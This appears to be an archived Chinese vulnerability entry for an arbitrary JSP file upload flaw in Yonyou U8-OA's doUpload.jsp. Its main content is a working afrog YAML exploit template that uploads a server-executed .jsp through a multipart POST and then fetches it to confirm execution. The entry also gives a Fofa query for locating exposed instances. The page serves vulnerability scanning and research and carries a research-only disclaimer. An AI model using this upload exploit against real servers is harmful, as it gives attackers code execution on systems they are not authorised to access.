---
title: 'yonyou-u8-doupload-fileupload: 用友U8-OA doUpload.jsp 任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友U8-OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-u8-doupload-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/Y99s4PR-W6LMsG_DiIw1Jl6-eSpSVtT-NVpgHGh4TpFg34DRmW5XwYe_y0IYzZ-JA2DkME2RSz2BVv3skegcSSXnhA2rE7UMvYpFKetXfaOONXfXW9R8gm1y4HI-
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-OA%E5%8D%8F%E5%90%8C%E5%B7%A5%E4%BD%9C%E7%B3%BB%E7%BB%9FdoUpload.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/jjjj1029056414/article/details/136250419
- https://cn-sec.com/archives/2532371.html
- https://cn-sec.com/archives/2517568.html
- https://blog.csdn.net/qq_36334672/article/details/136446075
- https://cn-sec.com/archives/2522653.html
- https://github.com/DarkZ8854/ppp2/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-OA%E5%8D%8F%E5%90%8C%E5%B7%A5%E4%BD%9C%E7%B3%BB%E7%BB%9FdoUpload.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
---

# yonyou-u8-doupload-fileupload: 用友U8-OA doUpload.jsp 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Y99s4PR-W6LMsG_DiIw1Jl6-eSpSVtT-NVpgHGh4TpFg34DRmW5XwYe_y0IYzZ-JA2DkME2RSz2BVv3skegcSSXnhA2rE7UMvYpFKetXfaOONXfXW9R8gm1y4HI-) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友U8-OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: title="用友U8-OA"

## PoC

```yaml
id: yonyou-u8-doupload-fileupload

info:
  name: 用友U8-OA doUpload.jsp 任意文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |-
    Fofa: title="用友U8-OA"
  reference:
    - https://mp.weixin.qq.com/s/Vgpy61ogRhbMrRon6L714Q
  tags: yonyou,fileupload
  created: 2024/02/23

set:
  filename: randomLowercase(6)
  rboundary: randomLowercase(8)
  randbody: randomLowercase(38)
rules:
  r0:
    request:
      method: POST
      path: /yyoa/portal/tools/doUpload.jsp
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"iconFile\"; filename=\"{{filename}}.jsp\"\r\n\
        Content-Type: application/octet-stream\r\n\
        \r\n\
        <% out.println(\"{{randbody}}\"); %>\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'window.returnValue') && response.body.bcontains(b'window.close()')
    output:
      search: '"\"(?P<jspname>.*?).jsp\";".bsubmatch(response.body)'
      jspname: search["jspname"]
  r1:
    request:
      method: GET
      path: /yyoa/portal/upload/{{jspname}}.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_yonyou-u8-doupload-fileupload-用友u8-oa-doupload-jsp-任意文件上传.yaml`](../../pocs/2025/2025_yonyou-u8-doupload-fileupload-用友u8-oa-doupload-jsp-任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-u8-doupload-fileupload.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-OA%E5%8D%8F%E5%90%8C%E5%B7%A5%E4%BD%9C%E7%B3%BB%E7%BB%9FdoUpload.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/jjjj1029056414/article/details/136250419
- https://cn-sec.com/archives/2532371.html
- https://cn-sec.com/archives/2517568.html
- https://blog.csdn.net/qq_36334672/article/details/136446075
- https://cn-sec.com/archives/2522653.html
- https://github.com/DarkZ8854/ppp2/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-OA%E5%8D%8F%E5%90%8C%E5%B7%A5%E4%BD%9C%E7%B3%BB%E7%BB%9FdoUpload.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
